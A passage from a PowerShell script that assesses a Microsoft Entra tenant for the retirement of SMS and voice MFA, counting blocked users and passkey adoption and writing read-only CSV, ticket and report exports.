        @($caOnPhoneNotPasskeyStrength | Where-Object State -eq 'enabled').Count
    }
    # Policies on the Register security information user action, every state, with the
    # effect each has on its own terms. A count of 0 means none was found in a complete
    # read; $null means the read failed. The two must never be confused.
    CaPoliciesOnRegistration   = if (-not $caReadable) { '(unreadable)' } else {
        (@($caRegistrationPolicies | ForEach-Object { "$($_.DisplayName) [$($_.State)] $($_.Effect)" }) -join ' | ')
    }
    CaRegistrationBlockingEnabled = if (-not $caReadable) { $null } else { $caRegistrationBlocking.Count }
    # The state of the blind spot, stated on every run rather than only when it is closed.
    # A summary that simply omits legacy MFA on a default run reads as a clean tenant.
    LegacyPerUserMfaChecked    = -not [bool]$SkipLegacyPerUserMfa
    LegacyPerUserMfaInForce    = @($rows | Where-Object { $_.PerUserMfaState -in @('enabled', 'enforced') }).Count
    LegacyPerUserMfaUnreadable = @($rows | Where-Object { $_.PerUserMfaState -eq $script:PerUserMfaUnreadable }).Count
    MigrationCandidates        = $candidateRows.Count
    Critical                   = @($candidateRows | Where-Object Risk -eq 'Critical').Count
    High                       = @($candidateRows | Where-Object Risk -eq 'High').Count
    Moderate                   = @($candidateRows | Where-Object Risk -eq 'Moderate').Count
    Low                        = @($candidateRows | Where-Object Risk -eq 'Low').Count
    PasswordlessCapableInScope = @($candidateRows | Where-Object { ($_.InSmsPolicyScope -or $_.InVoicePolicyScope) -and $_.IsPasswordlessCapable }).Count
    # Passkey adoption, counted over $rows -- every enabled user -- and not over
    # $candidateRows like the risk bands above it. The rollout question is "who in this
    # tenant still needs a passkey", and a user already off SMS entirely is still part of
    # that denominator. Naming the population in the field name rather than leaving it to
    # be inferred, because a numerator and a denominator drawn from different populations
    # is how this script previously reported a tenant as further behind than it was.
    #
    # The two do not sum to EnabledUsersAssessed on their own. A user with no row in the
    # registration report has an unknown passkey state, not an absent one, and counting
    # them as missing a passkey would inflate the gap with users nobody can assess. They
    # are the third term, already reported as UsersMissingFromReport, and the identity
    # UsersWithPasskey + UsersWithoutPasskey + UsersMissingFromReport = EnabledUsersAssessed
    # holds on every run.
    UsersWithPasskey           = @($rows | Where-Object { $_.PasskeyMethods }).Count
    UsersWithoutPasskey        = @($rows | Where-Object {
        -not $_.PasskeyMethods -and $_.AllMethodsRegistered -ne $script:NoReportRowMarker
    }).Count
    # Who has MFA beyond SMS and voice, over the same population and with the same third
    # term: UsersWithSurvivingMfa + UsersWithoutSurvivingMfa + UsersMissingFromReport =
    # EnabledUsersAssessed. "Without" is wider than BlockedAtRetirement: it also holds users
    # with no MFA method at all, and external and excluded users, who are not stopped by
    # the retirement because there is no phone to lose or they are counted elsewhere.
    # Taken from Get-MfaCoverage, which also builds the two coverage files, so each count is
    # the row count of the file it describes.
    UsersWithSurvivingMfa      = $mfaCoverage.Satisfied.Count
    UsersWithoutSurvivingMfa   = $mfaCoverage.NeedsSetup.Count
    # The headline operational number: users who hit the blocking registration prompt on
    # 2027-02-01 because a phone is the only thing they have that satisfies MFA. Narrower
    # than the risk bands, and the one to drive to zero before the date.
    # Internal users only. An external user whose only MFA method is a phone is counted in
    # ExternalPhoneOnly instead: same population ($candidateRows), same row flag, told
    # apart by ExternalUser, so the two add up to every row flagged BlockedAtRetirement.
    BlockedAtRetirement        = @($candidateRows | Where-Object { $_.BlockedAtRetirement -and -not $_.ExternalUser }).Count
    BlockedAdminsAtRetirement  = @($candidateRows | Where-Object { $_.BlockedAtRetirement -and -not $_.ExternalUser -and $_.IsAdmin }).Count
    # Does not depend on the Global Administrator read: external is decided from the user
    # object alone, so this is never null for that reason.
    ExternalPhoneOnly          = @($candidateRows | Where-Object { $_.BlockedAtRetirement -and $_.ExternalUser }).Count
    # BlockedAtRetirement split by the date the prompt applies to each user, over the same
    # $candidateRows, so Feb1 + Jul1 = BlockedAtRetirement on every run that reports them.
    # Both $null, not 0, when the Global Administrator read was incomplete: the rows then
    # put every internal user on 2027-02-01, which is safe for a deadline but would make
    # this split claim nobody is on the later date because they are a Global Administrator.
    BlockedFromFeb1            = $(if ($privilegeSet.GlobalAdminComplete) { @($candidateRows | Where-Object { $_.BlockedAtRetirement -and -not $_.ExternalUser -and $_.RetirementDate -eq $script:RetirementDateStandard }).Count } else { $null })
    BlockedFromJul1            = $(if ($privilegeSet.GlobalAdminComplete) { @($candidateRows | Where-Object { $_.BlockedAtRetirement -and -not $_.ExternalUser -and $_.RetirementDate -eq $script:RetirementDateLater }).Count } else { $null })
    GlobalAdminDateComplete    = $privilegeSet.GlobalAdminComplete
    GlobalAdminDateGaps        = (@($privilegeSet.GlobalAdminGaps) + @($privilegeSet.Gaps) | Select-Object -Unique) -join ' | '
    # Whether the destination is open. Every instruction this tool issues ends in "register
    # a passkey or Authenticator", which is only actionable if the method is enabled and
    # the user is inside its scope. A tenant can have a perfect work queue and move nobody.
    PasskeyPolicyState         = $passkeyScope.State
    AuthenticatorPolicyState   = $authenticatorScope.State
    UsersInPasskeyScope        = $passkeyScope.UserIds.Count
    UsersInAuthenticatorScope  = $authenticatorScope.UserIds.Count
    BlockedOutsidePasskeyScope = $blockedOutsidePasskey.Count
    BlockedOutsideAuthenticatorScope = $blockedOutsideAuthenticator.Count
    # The one to read first. These users lose their only working method on 2027-02-01 and
    # are inside the scope of nothing that survives it, so no campaign, nudge, or ticket
    # can move them until the policy changes. Fix this before sending anybody an email.
    BlockedWithNoDestination   = $blockedWithNoDestination.Count
    # A different signal from BlockedAtRetirement: not locked out -- a stronger method is
    # registered -- but the sign-in prompt they are used to seeing is still SMS or voice
    # today, and nothing changes that before it stops working. Computed across every
    # assessed user, not just the actionable bands: this is common among people who look
    # perfectly safe otherwise, including users already marked Low because they hold a
    # passwordless method they simply are not being prompted with.
    UsersDefaultingToPhonePrompt = @($rows | Where-Object {
            $_.Risk -ne 'Excluded' -and -not $_.BlockedAtRetirement -and
            $_.PreferredMethod -in $phonePreferredLabels
        }).Count
    UnrecognizedMethods        = (@($script:UnrecognizedMethods | Sort-Object) -join '; ')
    UsersExcludedByPattern     = @($rows | Where-Object Risk -eq 'Excluded').Count
    ExcludeUpnPattern          = (@($ExcludeUpnPattern) -join ' | ')
    UsersMissingFromReport     = @($rows | Where-Object { $_.AllMethodsRegistered -eq $script:NoReportRowMarker }).Count
    # How much of the work queue is probably not a person. Counted over the actionable
    # bands only, because that is the list somebody has to work through.
    StaleAccountsInActionList  = @($candidateRows | Where-Object {
            $_.Risk -in @('Critical', 'High', 'Moderate') -and
            (Get-SignInAgeSortKey $_.DaysSinceLastSignIn) -ge $script:StaleSignInDays -and
            (Get-SignInAgeSortKey $_.DaysSinceLastSignIn) -ne [int]::MaxValue
        }).Count
    NeverSignedInInActionList  = @($candidateRows | Where-Object {
            $_.Risk -in @('Critical', 'High', 'Moderate') -and
            $_.DaysSinceLastSignIn -eq $script:SignInAgeNever
        }).Count
    OldestReportRowUtc         = if ($reportTimestamps.Count -gt 0) { ($reportTimestamps | Sort-Object | Select-Object -First 1) } else { $null }
    OutputPath                 = (Resolve-Path -LiteralPath $OutputPath).Path
}

# The summary is printed once, at the very end, by being returned -- see the foot of this
# script. It used to be written to the host here *and* returned, which rendered the whole
# block twice on an interactive run: thirty lines of summary, the findings, then the same
# thirty lines again. Returning it alone gets both cases right, because PowerShell renders
# an uncaptured object and stays quiet about a captured one.

# The action list is written on every run: it is the spreadsheet a technician works from,
# and it costs nothing, being derived from data already in memory. No extra Graph calls.
#
# Emitting the list is read-only. Creating and populating the migration security group
# stays a deliberate manual step, because that is a write and this tool does not write.
$actionListPath = [System.IO.Path]::ChangeExtension($OutputPath, $null).TrimEnd('.') + '_ActionList.csv'
# @() is load-bearing: a tenant where nobody lands in an actionable band -- the good
# outcome this whole tool works toward -- makes New-ActionList return an empty collection,
# which PowerShell unrolls to $null on assignment, and $null fails Export-AssessmentCsv's
# parameter binding. The first genuinely clean tenant this ran against crashed here after
# every Graph call had already been paid for.
$actionListRows = @(New-ActionList -Rows $rows)

Export-AssessmentCsv -Data $actionListRows -Path $actionListPath -HeaderWhenEmpty $script:ActionListColumns -SkipAclHardening:$SkipAclHardening
$summary | Add-Member -NotePropertyName ActionListPath -NotePropertyValue (Resolve-Path -LiteralPath $actionListPath).Path
Write-Host "Action list ($($actionListRows.Count) users, attach this to a ticket): $actionListPath" -ForegroundColor Green

# Who can satisfy MFA once SMS and voice are retired, and who needs something set up. Written
# on every run from every enabled user, so -IncludeUnaffected is not needed to get the whole
# tenant. Both are user lists with registered methods -- NeedsSetup is a list of who cannot
# satisfy MFA -- so they are written like every other export, restricted to the owner.
$stem = [System.IO.Path]::ChangeExtension($OutputPath, $null).TrimEnd('.')
$mfaSatisfiedPath = $stem + '_MfaSatisfied.csv'
$mfaNeedsSetupPath = $stem + '_MfaNeedsSetup.csv'
Export-AssessmentCsv -Data $mfaCoverage.Satisfied -Path $mfaSatisfiedPath -HeaderWhenEmpty $script:MfaSatisfiedColumns -SkipAclHardening:$SkipAclHardening
Export-AssessmentCsv -Data $mfaCoverage.NeedsSetup -Path $mfaNeedsSetupPath -HeaderWhenEmpty $script:MfaNeedsSetupColumns -SkipAclHardening:$SkipAclHardening
$summary | Add-Member -NotePropertyName MfaSatisfiedPath -NotePropertyValue (Resolve-Path -LiteralPath $mfaSatisfiedPath).Path
$summary | Add-Member -NotePropertyName MfaNeedsSetupPath -NotePropertyValue (Resolve-Path -LiteralPath $mfaNeedsSetupPath).Path

# The two actionable no-passkey exports, written on every run for the same reason the action
# list is: both are derived from rows already in memory and cost no Graph call.
#
#   <stem>_NoPasskey_Nonprivileged.csv       known, enabled, in-scope nonprivileged users
#                                            without a registered passkey. NOT everyone
#                                            without one: users with unknown registration
#                                            status, privileged users and pattern-excluded
#                                            users are outside it, each counted elsewhere.
#   <stem>_SmsVoiceUsers_NoPasskey.csv       the subset who also hold a retiring phone
#                                            method -- the campaign targeting list.
#
# The second is a strict subset of the first and must never be read as the whole no-passkey
# population: a user with a passkey-less laptop-only profile and no phone number is in the
# first file and not the second, and still needs a passkey.
#
# Both are built from $rows rather than $affectedRows or $candidateRows. A user already off
# phone methods entirely is not a migration candidate and is correctly absent from the
# default assessment export, but the rollout question is asked of the whole tenant. Every
# row in $rows is an enabled user: the user read filters on accountEnabled, so enablement is
# settled upstream and these files inherit it rather than re-testing a column that does not
# exist. Guests are included and named by UserType, matching the assessment CSV -- a guest
# with a phone number is targeted by the retirement exactly like a member.
#
# Privileged accounts are held back from both, by design, and counted separately. They are
# a hand-worked remediation track: a Global Administrator does not belong in a bulk
# registration campaign. "Omitted from this campaign" is NOT "does not need a passkey" and
# NOT "low risk" -- it is the opposite, and the console says so.
#
# Emitting the lists is read-only. Creating the security group, adding members, enabling
# methods and configuring the registration campaign all stay manual, because all four are
# writes.
# Both paths were set, and any earlier copy removed, before the assessment CSV was written.

# One classifier, two populations, so the files and every number quoted about them come
# from the same logic. @() for the same reason as the action list above: an empty result
# unrolls to $null on assignment and fails Export-AssessmentCsv's parameter binding, and
# here the empty case is the outcome the whole project works toward.
$noPasskeyArgs = @{
    Rows                = $rows
    PhoneMethods        = $phoneMethods
    PasskeyMethods      = $passkeyMethods
    SurvivingMfaMethods = $survivingMfaMethods
    PrivilegedUserIds   = $privilegeSet.UserIds
    PrivilegeSources    = $privilegeSet.Sources
    TenantId            = [string]$summary.TenantId
}
$allNoPasskey = @(Get-NoPasskeyCandidate @noPasskeyArgs)
$allCampaign = @(Get-NoPasskeyCandidate @noPasskeyArgs -RequirePhoneMethod)

# Kept and omitted are split from one evaluated collection, so they sum to the qualifying
# population by construction. Each omitted count therefore contains only users who would
# otherwise have been on that specific file, and the two files' omitted counts can differ.
$noPasskeySplit = Split-NoPasskeyCandidate -Candidates $allNoPasskey
$campaignSplit = Split-NoPasskeyCandidate -Candidates $allCampaign
$noPasskeyRows = @($noPasskeySplit.Kept)
$noPasskeyOmitted = @($noPasskeySplit.PrivilegedOmitted)
$noPasskeyExternalOmitted = @($noPasskeySplit.ExternalOmitted)
$campaignRows = @($campaignSplit.Kept)
$campaignOmitted = @($campaignSplit.PrivilegedOmitted)
$campaignExternalOmitted = @($campaignSplit.ExternalOmitted)

# Reconcile the list against UsersWithoutPasskey before anything is written. Field values
# only -- no names -- so the warning can be pasted into a ticket or a bug report.
foreach ($unlisted in @(Get-UnlistedNoPasskeyRow -Rows $rows -Listed $allNoPasskey)) {
    $allValue = $unlisted.AllMethodsRegistered
    $allType = if ($null -eq $allValue) { 'null' } else { $allValue.GetType().Name }
    Write-Warning ("An enabled user without a passkey is on neither no-passkey list. UserId=$($unlisted.UserId); " +
        "Risk=$($unlisted.Risk); UserType=$($unlisted.UserType); IsAdmin=$($unlisted.IsAdmin); " +
        "AllMethodsRegistered=[$allValue] ($allType); PrivilegeSource=[$($unlisted.PrivilegeSource)]. " +
        'This is a bug in the assessment: please report these fields.')
}

if ($privilegeSet.Complete) {
    Export-AssessmentCsv -Data @($noPasskeyRows | Select-Object $script:NoPasskeyCandidateColumns) `
        -Path $noPasskeyListPath -HeaderWhenEmpty $script:NoPasskeyCandidateColumns -SkipAclHardening:$SkipAclHardening
    Export-AssessmentCsv -Data @($campaignRows | Select-Object $script:NoPasskeyCandidateColumns) `
        -Path $campaignListPath -HeaderWhenEmpty $script:NoPasskeyCandidateColumns -SkipAclHardening:$SkipAclHardening

    # Counts come off the collections that were just written, not from a second filter over
    # $rows. Two expressions meant to agree and evaluated separately is how this script
    # previously printed a number the file did not contain.
    $summary | Add-Member -NotePropertyName CampaignCandidates -NotePropertyValue $campaignRows.Count
    $summary | Add-Member -NotePropertyName CampaignCandidateListPath -NotePropertyValue (Resolve-Path -LiteralPath $campaignListPath).Path
    $summary | Add-Member -NotePropertyName NoPasskeyNonprivileged -NotePropertyValue $noPasskeyRows.Count
    $summary | Add-Member -NotePropertyName NoPasskeyListPath -NotePropertyValue (Resolve-Path -LiteralPath $noPasskeyListPath).Path
    $summary | Add-Member -NotePropertyName CampaignPrivilegedOmitted -NotePropertyValue $campaignOmitted.Count
    $summary | Add-Member -NotePropertyName NoPasskeyPrivilegedOmitted -NotePropertyValue $noPasskeyOmitted.Count
    $summary | Add-Member -NotePropertyName CampaignExternalOmitted -NotePropertyValue $campaignExternalOmitted.Count
    $summary | Add-Member -NotePropertyName NoPasskeyExternalOmitted -NotePropertyValue $noPasskeyExternalOmitted.Count

    # The group-import file: the no-passkey list above, cut to licensed users, in the shape
    # Entra's own "Import members" template takes (one header line, one object ID per line).
    # Cut from $noPasskeyRows, never rebuilt, so it inherits every hold-back that list has --
    # privileged, external, excluded by pattern, passkey registered, no report row -- and can only be
    # narrower. Object IDs rather than UPNs because a UPN can change between this run and the
    # upload. The ID is checked to be GUID-shaped characters only, so nothing in this file
    # can be read as a formula or a second column; Graph's ids always are.
    $groupImportIds = [System.Collections.Generic.List[string]]::new()
    $groupUnlicensed = 0
    $groupLicenseUnknown = 0
    foreach ($candidate in $noPasskeyRows) {
        $id = [string](Get-PropertyValue $candidate 'UserId')
        $state = if ($id -and $licenseStateById.ContainsKey($id)) { $licenseStateById[$id] } else { 'unknown' }
        if ($state -eq 'licensed' -and $id -match '^[A-Za-z0-9-]+$') { $groupImportIds.Add($id) }
        elseif ($state -eq 'unlicensed') { $groupUnlicensed++ }
        else { $groupLicenseUnknown++ }
    }
    $groupImportLines = @('Member object ID or user principal name [memberObjectIdOrUpn] Required') + @($groupImportIds)
    Write-ProtectedFile -TargetPath $groupImportPath -SkipAclHardening:$SkipAclHardening -Writer {
        param($Destination)
        # No byte-order mark: this file is uploaded to the admin center, not opened in Excel.
        $groupImportLines | Set-Content -LiteralPath $Destination -Encoding utf8NoBOM
    }
    $summary | Add-Member -NotePropertyName CampaignGroupImportCount -NotePropertyValue $groupImportIds.Count
    $summary | Add-Member -NotePropertyName CampaignGroupUnlicensedOmitted -NotePropertyValue $groupUnlicensed
    $summary | Add-Member -NotePropertyName CampaignGroupLicenseUnknownOmitted -NotePropertyValue $groupLicenseUnknown
    $summary | Add-Member -NotePropertyName CampaignGroupImportPath -NotePropertyValue (Resolve-Path -LiteralPath $groupImportPath).Path
}
else {
    # The documented failure policy, applied in one place: privilege discovery did not
    # complete, so neither targeting export is published. The assessment CSV, action list,
    # tickets and HTML report are all still written -- they describe the tenant and do not
    # claim a safe targeting population -- and the limitation travels with them.
    #
    # Any file of either name from an EARLIER run was removed before the first write, and the
    # run would have stopped had that failed. A stale list sitting beside today's fresh
    # assessment is the failure this branch exists to prevent: it has today's folder, today's
    # neighbours and yesterday's population, and nothing on it says so.
    foreach ($removed in $removedStaleExports) {
        Write-Warning "Removed a previous run's $removed so it cannot be read as this run's result."
    }

    # $null, not 0. A zero here would read as "nobody needs targeting", which is the
    # opposite of what an unreadable privilege set means.
    $summary | Add-Member -NotePropertyName CampaignCandidates -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName CampaignCandidateListPath -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName NoPasskeyNonprivileged -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName NoPasskeyListPath -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName CampaignPrivilegedOmitted -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName NoPasskeyPrivilegedOmitted -NotePropertyValue $null
    # Null with the rest: whether an external user would have been held back as privileged
    # instead is part of what could not be read.
    $summary | Add-Member -NotePropertyName CampaignExternalOmitted -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName NoPasskeyExternalOmitted -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName CampaignGroupImportCount -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName CampaignGroupUnlicensedOmitted -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName CampaignGroupLicenseUnknownOmitted -NotePropertyValue $null
    $summary | Add-Member -NotePropertyName CampaignGroupImportPath -NotePropertyValue $null
}

$summary | Add-Member -NotePropertyName PrivilegeDiscoveryComplete -NotePropertyValue $privilegeSet.Complete
$summary | Add-Member -NotePropertyName PrivilegedUsersFound -NotePropertyValue $(if ($privilegeSet.Complete) { $privilegeSet.Count } else { $null })
$summary | Add-Member -NotePropertyName PrivilegeDiscoveryGaps -NotePropertyValue (@($privilegeSet.Gaps) -join ' | ')
$summary | Add-Member -NotePropertyName PrivilegeCoverageNote -NotePropertyValue $privilegeSet.CoverageNote

if ($ExportFixScript) {
    $fixPath = [System.IO.Path]::ChangeExtension($OutputPath, $null).TrimEnd('.') + '_Remediation.ps1'
    # Full rows, not the action list: the action list is deliberately narrow and does not
    # carry PerUserMfaState. The function filters to the actionable bands itself.
    $written = New-RemediationScript -Rows $rows -Path $fixPath -Customer $CustomerName `
        -GeneratedFrom (Resolve-Path -LiteralPath $OutputPath).Path `
        -SkipAclHardening:$SkipAclHardening
    $summary | Add-Member -NotePropertyName FixScriptPath -NotePropertyValue $written
    Write-Host "Remediation commands (review before running; nothing has been run): $written" -ForegroundColor Green
}

if ($HtmlReport) {
    $htmlPath = [System.IO.Path]::ChangeExtension($OutputPath, 'html')
    $written = New-HtmlReport -Summary $summary -Rows $exportRows -Path $htmlPath -Customer $CustomerName -SkipAclHardening:$SkipAclHardening
    $summary | Add-Member -NotePropertyName HtmlReportPath -NotePropertyValue (Resolve-Path -LiteralPath $written).Path
    Write-Host "Client report: $written" -ForegroundColor Green
}

if ($ExportTickets) {
    $ticketPath = [System.IO.Path]::ChangeExtension($OutputPath, $null).TrimEnd('.') + '_Tickets.csv'

    # Default the history beside the ticket CSV. With dated output folders that will not be
    # found, which is why -TicketHistoryPath exists and why the console says which file was used.
    $historyPath = if ($TicketHistoryPath) { $TicketHistoryPath }
                   else { [System.IO.Path]::ChangeExtension($OutputPath, $null).TrimEnd('.') + '_TicketHistory.json' }

    $history = if ($IgnoreTicketHistory) { @{} } else { Get-TicketHistory -Path $historyPath }

    $ticketResult = New-TicketExport -Rows $rows -Path $ticketPath -Customer $CustomerName `
        -MaxIndividual $MaxIndividualTickets -History $history `
        -SkipAclHardening:$SkipAclHardening -Now $assessmentStartUtc

    Save-TicketHistory -Path $historyPath -History $ticketResult.History -SkipAclHardening:$SkipAclHardening

    $summary | Add-Member -NotePropertyName TicketExportPath -NotePropertyValue (Resolve-Path -LiteralPath $ticketResult.Path).Path
    $summary | Add-Member -NotePropertyName TicketsGenerated -NotePropertyValue $ticketResult.Count
    $summary | Add-Member -NotePropertyName TicketsSuppressedAsAlreadyRaised -NotePropertyValue $ticketResult.Suppressed
    $summary | Add-Member -NotePropertyName TicketHistoryPath -NotePropertyValue (Resolve-Path -LiteralPath $historyPath).Path

    Write-Host "Ticket queue ($($ticketResult.Count) tickets): $($ticketResult.Path)" -ForegroundColor Green
    if ($ticketResult.Suppressed -gt 0) {
        Write-Host "  $($ticketResult.Suppressed) user(s) already ticketed by an earlier run and not raised again. History: $historyPath" -ForegroundColor Cyan
    }
    if ($IgnoreTicketHistory) {
        Write-Host '  -IgnoreTicketHistory was set, so every actionable user was ticketed regardless of previous runs.' -ForegroundColor Yellow
    }
}

# The headline, stated as people rather than rows. A run against a real tenant produced
# twenty-four rows, a nine-user action list, and two people who actually lose their
# sign-in -- and nothing on screen said which number was which.
Write-Host ''
if ($summary.BlockedAtRetirement -gt 0) {
    $adminNote = if ($summary.BlockedAdminsAtRetirement -gt 0) { " $($summary.BlockedAdminsAtRetirement) of them privileged." } else { '' }
    if ($summary.GlobalAdminDateComplete) {
        # Split by the date each user's prompt applies, because the two groups are worked to
        # different deadlines. Once 2027-02-01 has gone by and 2027-07-01 has not, the later
        # group is the one a technician can still get ahead of, so it is printed first.
        $standardLine = if ($summary.BlockedFromFeb1 -gt 0) { "$($summary.BlockedFromFeb1) user(s) $($retirementWording.BlockedLine)" } else { $null }
        $laterLine = if ($summary.BlockedFromJul1 -gt 0) { "$($summary.BlockedFromJul1) user(s) $($retirementWording.LaterBlockedLine)" } else { $null }
        $ordered = if ($retirementWording.Passed -and -not $retirementWording.LaterPassed) { @($laterLine, $standardLine) } else { @($standardLine, $laterLine) }
        foreach ($line in $ordered | Where-Object { $_ }) { Write-Host $line -ForegroundColor Red }
        if ($summary.BlockedAdminsAtRetirement -gt 0) { Write-Host "$($summary.BlockedAdminsAtRetirement) of these $($summary.BlockedAtRetirement) are privileged." -ForegroundColor Red }
    }
    else {
        Write-Host "$($summary.BlockedAtRetirement) user(s) $($retirementWording.BlockedLine)$adminNote" -ForegroundColor Red
        # Unknown is not zero: the rows put every internal user on the earlier date rather
        # than claim the later one for somebody this run could not show was entitled to it.
        Write-Host "Which of them are active Global Administrators, who have until $script:RetirementDateLater, could not be determined; every internal user is shown on $script:RetirementDateStandard." -ForegroundColor Yellow
    }
    Write-Host 'This is the number to drive to zero. Everything else is posture.' -ForegroundColor Red
}
else {
    Write-Host $retirementWording.NobodyBlockedLine -ForegroundColor Green
}

# Its own line, after the stopped count rather than inside it: the instruction that count
# carries ("register a passkey") is one these users cannot follow in this tenant yet.
if ($summary.ExternalPhoneOnly -gt 0) {
    Write-Host "$($summary.ExternalPhoneOnly) user(s) $($retirementWording.ExternalLine)" -ForegroundColor Yellow
}

# Whether the exit exists. Printed immediately after the lockout number because it changes
# what that number means: users who cannot reach a surviving method are not a campaign
# problem, they are a policy problem, and no amount of chasing moves them.
if ($summary.PasskeyPolicyState -ne 'enabled' -and $summary.AuthenticatorPolicyState -ne 'enabled') {
    Write-Host "`nNeither passkeys (fido2: $($summary.PasskeyPolicyState)) nor Microsoft Authenticator ($($summary.AuthenticatorPolicyState)) is enabled in the authentication methods policy." -ForegroundColor Red
    Write-Host 'There is nowhere for these users to go. Enable a surviving method before sending anybody a ticket, or the whole queue is unactionable.' -ForegroundColor Red
}
elseif ($summary.BlockedWithNoDestination -gt 0) {
    Write-Host "`n$($summary.BlockedWithNoDestination) of the blocked user(s) are in scope for neither passkeys nor Microsoft Authenticator." -ForegroundColor Red
    Write-Host 'They cannot register the method they are about to be told to register. Widen the policy scope to include them, then run the campaign.' -ForegroundColor Red
    Write-Host "Passkey scope covers $($summary.UsersInPasskeyScope) enabled user(s); Authenticator scope covers $($summary.UsersInAuthenticatorScope)." -ForegroundColor Yellow
}
elseif ($summary.BlockedAtRetirement -gt 0) {
    Write-Host "Every blocked user is in scope for passkeys or Microsoft Authenticator, so the campaign can reach all of them." -ForegroundColor Green
}

# Passkey adoption, which is the rollout's own progress bar rather than a retirement risk.
# Printed after the lockout numbers because it is the slower, larger piece of work: driving
# BlockedAtRetirement to zero only needs any surviving method, and Authenticator counts.
Write-Host ''
# The passkey picture, as the five numbers an operator asks for and in the order they ask.
# Every one names its own population, because the denominators here genuinely differ and
# quoting a percentage against the wrong one is how a rollout gets reported as finished.
#
# Deliberately NOT a "ready" or "compliant" figure. Nothing in this run verifies that a
# registered passkey has ever been used, that the user is inside the passkey policy's
# scope, or that any sign-in succeeded under the tenant's Conditional Access. A label
# implying any of that would be a claim this tool has not earned.
$pk = {
    param($Name)
    $value = Get-PropertyValue $summary $Name
    if ($null -eq $value) { 'not available' } else { [string]$value }
}

Write-Host ''
Write-Host 'Passkey registration' -ForegroundColor Magenta
Write-Host "  Enabled users assessed             $($summary.EnabledUsersAssessed)" -ForegroundColor Cyan
Write-Host "  Users with a registered passkey    $($summary.UsersWithPasskey)" -ForegroundColor Cyan
Write-Host "  Users without a registered passkey $($summary.UsersWithoutPasskey)" -ForegroundColor Cyan
Write-Host "  Users with unknown status          $($summary.UsersMissingFromReport)   (no row in the registration report)" -ForegroundColor $(if ($summary.UsersMissingFromReport -gt 0) { 'Yellow' } else { 'Cyan' })
Write-Host "  SMS/voice users without a passkey  $(& $pk 'CampaignCandidates')   (a subset of the line above it, not the whole of it)" -ForegroundColor Cyan

# The identity that makes the three known populations auditable. Printed rather than
# assumed, because it is the arithmetic a reader checks first.
Write-Host "  With + without + unknown = $($summary.UsersWithPasskey) + $($summary.UsersWithoutPasskey) + $($summary.UsersMissingFromReport) = $($summary.EnabledUsersAssessed) enabled users assessed." -ForegroundColor DarkGray
if ($summary.EnabledUsersAssessed -gt 0) {
    # Report coverage stated separately from adoption, so a low adoption figure built on
    # thin evidence cannot be mistaken for a well-measured one.
    $known = $summary.UsersWithPasskey + $summary.UsersWithoutPasskey
    $coverage = [math]::Round((100.0 * $known / $summary.EnabledUsersAssessed), 1)
    $adoption = if ($known -gt 0) { [math]::Round((100.0 * $summary.UsersWithPasskey / $known), 1) } else { 0 }
    Write-Host "  Adoption $adoption% of the $known user(s) whose registration could be read; report coverage $coverage% of enabled users." -ForegroundColor DarkGray
}

Write-Host ''
Write-Host 'MFA beyond SMS and voice' -ForegroundColor Magenta
Write-Host "  Users holding one                  $($summary.UsersWithSurvivingMfa)   (Authenticator, passkey, FIDO2, Windows Hello, OATH, certificate, ...)" -ForegroundColor Cyan
Write-Host "  Users holding none                 $($summary.UsersWithoutSurvivingMfa)   (a phone only, or no MFA method at all)" -ForegroundColor Cyan
Write-Host "  With + without + unknown = $($summary.UsersWithSurvivingMfa) + $($summary.UsersWithoutSurvivingMfa) + $($summary.UsersMissingFromReport) = $($summary.EnabledUsersAssessed) enabled users assessed." -ForegroundColor DarkGray
Write-Host '  Registered methods, not usage.' -ForegroundColor DarkGray
Write-Host "  Holding one:  $($summary.MfaSatisfiedPath)" -ForegroundColor Green
Write-Host "  Holding none: $($summary.MfaNeedsSetupPath)" -ForegroundColor Green
if ($mfaCoverage.Unknown -gt 0) {
    Write-Host "  $($mfaCoverage.Unknown) user(s) with no row in the registration report are in neither file; check them in the Entra portal." -ForegroundColor Yellow
}

# Privileged accounts, and whether the question was answered at all.
if (-not $privilegeSet.Complete) {
    Write-Host ''
    Write-Host 'Privileged-account discovery did not complete, so the actionable exports were NOT written.' -ForegroundColor Red
    foreach ($gap in $privilegeSet.Gaps) { Write-Host "  $gap" -ForegroundColor Red }
    Write-Host '  The assessment CSV, action list and report above are still accurate for the tenant. What is withheld is the targeting list, because a run that cannot see who is privileged cannot promise an administrator is not on it.' -ForegroundColor Yellow
    Write-Host "  Every row reads PrivilegeSource '$($script:PrivilegeNotDetermined)' rather than blank, so no row asserts a user is unprivileged." -ForegroundColor Yellow
}
else {
    Write-Host ''
    # Not "hold a directory role": the set includes standing owners of role-holding groups,
    # who are held back as a conservative exclusion without holding a role themselves.
    $ownerOnly = @($privilegeSet.Sources.Values | Where-Object { $_ -eq 'RoleHoldingGroupOwner' }).Count
    Write-Host "Held back as privileged: $($privilegeSet.Count) enabled user(s), of whom $ownerOnly are held back only for standing ownership of a role-holding group (a conservative exclusion, not a role)." -ForegroundColor Cyan
    Write-Host "  Omitted from the no-passkey export: $($noPasskeyOmitted.Count). Omitted from the SMS/voice campaign list: $($campaignOmitted.Count)." -ForegroundColor Cyan
    Write-Host '  Omitted means handled separately, NOT lower risk and NOT "does not need a passkey" -- a privileged account without one is the most exposed row in the tenant. Work those by hand from the assessment CSV, where PrivilegeSource names why each was held back.' -ForegroundColor Yellow
    Write-Host "  Coverage: $($privilegeSet.CoverageNote)" -ForegroundColor DarkGray

    # Printed even at zero, so the operator who once removed them by hand can see the tool
    # now does it. A privileged external user is counted above, not here.
    Write-Host ''
    Write-Host "External users held out of the lists (they cannot register a passkey in this tenant): $($noPasskeyExternalOmitted.Count) from the no-passkey export, $($campaignExternalOmitted.Count) from the SMS/voice campaign list." -ForegroundColor $(if ($noPasskeyExternalOmitted.Count -gt 0) { 'Yellow' } else { 'Cyan' })
    if ($noPasskeyExternalOmitted.Count -gt 0) {
        Write-Host '  They stay in the assessment CSV (ExternalUser = True). Give them Microsoft Authenticator or another surviving method in this tenant, or, where their home organization uses Microsoft Entra, trust its MFA in cross-tenant access settings.' -ForegroundColor Cyan
    }

    Write-Host ''
